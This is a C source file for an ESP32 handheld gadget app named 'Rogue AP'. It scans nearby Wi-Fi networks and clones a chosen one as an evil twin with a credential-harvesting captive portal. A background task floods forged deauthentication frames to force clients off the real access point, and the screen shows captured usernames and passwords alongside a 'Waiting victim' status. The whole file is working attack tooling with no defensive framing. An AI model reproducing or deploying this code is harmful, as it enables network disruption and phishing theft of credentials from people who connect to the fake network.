#include "app.h"
#include "ap_list.h"
#include "wifi_common.h"
#include "wifi_raw.h"
#include "evil_portal.h"
#include "config.h"
#include "display/ssd1306.h"
#include "ui/ui.h"
#include "esp_wifi.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/portmacro.h"
#include "esp_log.h"
#include <stdio.h>
#include <string.h>

static const char *TAG = "app_rogue_ap";

static const uint16_t s_lock_closed[16] = {
    0x07E0, 0x0810, 0x0810, 0x0810, 0x1FF8, 0x3FFC, 0x3FFC, 0x3C3C,
    0x3C3C, 0x3E7C, 0x3E7C, 0x3FFC, 0x3FFC, 0x1FF8, 0x0FF0, 0x0000,
};

static const uint16_t s_lock_open[16] = {
    0x07E0, 0x0010, 0x0010, 0x0010, 0x1FF8, 0x3FFC, 0x3FFC, 0x3C3C,
    0x3C3C, 0x3E7C, 0x3E7C, 0x3FFC, 0x3FFC, 0x1FF8, 0x0FF0, 0x0000,
};

typedef enum {
    VIEW_SCAN,
    VIEW_RUN,
} twin_view_t;

static wifi_ap_record_t s_aps[AP_LIST_MAX];
static int s_ap_count;
static int s_top;
static int s_sel;
static twin_view_t s_view;

static uint8_t s_bssid[6];
static uint8_t s_channel;
static char s_ssid[33];

static volatile bool s_deauth_run;
static volatile bool s_deauth_on;
static volatile uint32_t s_deauth_frames;
static TaskHandle_t s_task;
static int64_t s_last_draw_ms;
static int s_phase;

static void deauth_task(void *arg)
{
    (void)arg;
    uint8_t frame[26];
    uint32_t seq = 0;

    while (s_deauth_run) {
        if (!s_deauth_on) {
            vTaskDelay(pdMS_TO_TICKS(20));
            continue;
        }
        wraw_build_deauth(frame, s_bssid, NULL, s_bssid);
        wraw_set_seq(frame, (uint16_t)seq++);
        wraw_send(frame, sizeof(frame));
        s_deauth_frames++;
        vTaskDelay(pdMS_TO_TICKS(15));
    }

    s_task = NULL;
    vTaskDelete(NULL);
}

static int ap_client_count(void)
{
    wifi_sta_list_t list;
    memset(&list, 0, sizeof(list));
    esp_err_t err = esp_wifi_ap_get_sta_list(&list);
    if (err != ESP_OK) {
        return 0;
    }
    return list.num;
}

static void draw_run(void)
{
    char line[96];
    char user[65] = {0};
    char pass[65] = {0};
    int creds = portal_cred_count();
    if (creds > 0) {
        portal_get_last_cred(user, sizeof(user), pass, sizeof(pass));
    }
    bool dns_up = false;
    bool http_up = false;
    portal_get_status(&dns_up, &http_up);
    int clients = ap_client_count();

    bool unlock = (s_phase % 10) < 2;
    int bob = (unlock && (s_phase % 10) == 0) ? -1 : 0;

    ssd1306_clear();
    ui_header("Rogue AP");

    snprintf(line, sizeof(line), "D:%s", s_deauth_on ? "ON" : "OFF");
    ssd1306_draw_text(OLED_WIDTH - ssd1306_text_width(line) - 2, 2, line, true);

    snprintf(line, sizeof(line), "SSID:%.15s", s_ssid);
    ui_text(2, 11, line);

    snprintf(line, sizeof(line), "CH:%2d Cli:%d Cred:%d", s_channel, clients, creds);
    ui_text(2, 19, line);

    if (creds > 0) {
        if ((s_phase % 2) == 0) {
            ui_fill_round_rect(2, 26, 58, 10);
            ssd1306_draw_text(7, 28, "CAPTURED", false);
        } else {
            ui_draw_round_rect(2, 26, 58, 10);
            ssd1306_draw_text(7, 28, "CAPTURED", true);
        }
        snprintf(line, sizeof(line), "U:%s", user);
        ui_marquee(24, 36, 102, line, s_phase / 2);
        snprintf(line, sizeof(line), "P:%s", pass);
        ui_marquee(24, 45, 102, line, s_phase / 2);
    } else {
        if (dns_up && http_up) {
            ui_text(2, 28, "Portal ready");
            if ((s_phase % 4) < 2) {
                ui_fill_round_rect(80, 29, 4, 4);
            }
        } else {
            snprintf(line, sizeof(line), "Starting%.*s", (s_phase % 4), "...");
            ui_text(2, 28, line);
        }
        ui_text(24, 36, "Waiting victim");
        ui_text(24, 45, "192.168.4.1");
    }

    ui_draw_bitmap16(4, 36 + bob, unlock ? s_lock_open : s_lock_closed, false);

    ui_footer_back("OK:deauth");
    ssd1306_flush();
}
static void stop_run(void)
{
    s_deauth_run = false;
    s_deauth_on = false;
    for (int i = 0; i < 40 && s_task; i++) {
        vTaskDelay(pdMS_TO_TICKS(5));
    }
    portal_stop();
    wifi_switch_mode(WIFI_MODE_STA);
    s_view = VIEW_SCAN;
}

static void start_twin(void)
{
    memcpy(s_bssid, s_aps[s_sel].bssid, 6);
    s_channel = s_aps[s_sel].primary;
    memcpy(s_ssid, s_aps[s_sel].ssid, 32);
    s_ssid[32] = '\0';
    if (s_ssid[0] == '\0') {
        strcpy(s_ssid, "Free WiFi");
    }

    esp_err_t err = wifi_switch_mode(WIFI_MODE_AP);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "mode switch failed: %s", esp_err_to_name(err));
    }
    wifi_ap_configure(s_ssid, s_channel, false);
    wifi_set_channel(s_channel);
    wifi_ap_enable_captive_portal();

    portal_set_site(PORTAL_SITE_GENERIC);
    portal_reset();
    err = portal_start();
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "portal start failed: %s", esp_err_to_name(err));
    }

    s_deauth_frames = 0;
    s_deauth_on = true;
    s_deauth_run = true;
    s_task = NULL;
    if (xTaskCreate(deauth_task, "twin_deauth", 3072, NULL, 6, &s_task) != pdPASS) {
        s_deauth_run = false;
        s_deauth_on = false;
    }

    s_view = VIEW_RUN;
    s_phase = 0;
    s_last_draw_ms = 0;
    draw_run();
}

static void scan_aps(void)
{
    ssd1306_clear();
    ui_header("Rogue AP");
    ui_center(28, "Scanning...");
    ui_footer_back("wait...");
    ssd1306_flush();

    wifi_switch_mode(WIFI_MODE_STA);
    s_ap_count = ap_list_scan(s_aps, AP_LIST_MAX);
    s_top = 0;
    s_sel = 0;
    buttons_flush();
    ap_list_draw("Rogue AP", s_aps, s_ap_count, s_top, s_sel);
}

static void on_enter(void)
{
    s_view = VIEW_SCAN;
    s_top = 0;
    s_sel = 0;
    s_deauth_run = false;
    s_task = NULL;

    scan_aps();
}

static void on_leave(void)
{
    if (s_view == VIEW_RUN) {
        stop_run();
    }
}

static void on_event(btn_event_t evt)
{
    if (s_view == VIEW_SCAN) {
        if (s_ap_count <= 0) {
            if (evt == BTN_EVT_SELECT) {
                scan_aps();
            }
            return;
        }
        if (evt == BTN_EVT_UP) {
            s_sel = (s_sel - 1 + s_ap_count) % s_ap_count;
        } else if (evt == BTN_EVT_DOWN) {
            s_sel = (s_sel + 1) % s_ap_count;
        } else if (evt == BTN_EVT_SELECT) {
            start_twin();
            return;
        } else {
            return;
        }
        if (s_sel < s_top) {
            s_top = s_sel;
        } else if (s_sel >= s_top + AP_LIST_ROWS) {
            s_top = s_sel - AP_LIST_ROWS + 1;
        }
        ap_list_draw("Rogue AP", s_aps, s_ap_count, s_top, s_sel);
    } else {
        if (evt == BTN_EVT_SELECT) {
            s_deauth_on = !s_deauth_on;
            draw_run();
        }
    }
}

static void on_tick(void)
{
    if (s_view != VIEW_RUN) {
        return;
    }
    int64_t now_ms = esp_timer_get_time() / 1000;
    if (now_ms - s_last_draw_ms >= 100) {
        s_last_draw_ms = now_ms;
        s_phase++;
        draw_run();
    }
}

const app_t app_rogue_ap = {
    .name = "Rogue AP",
    .enter = on_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};
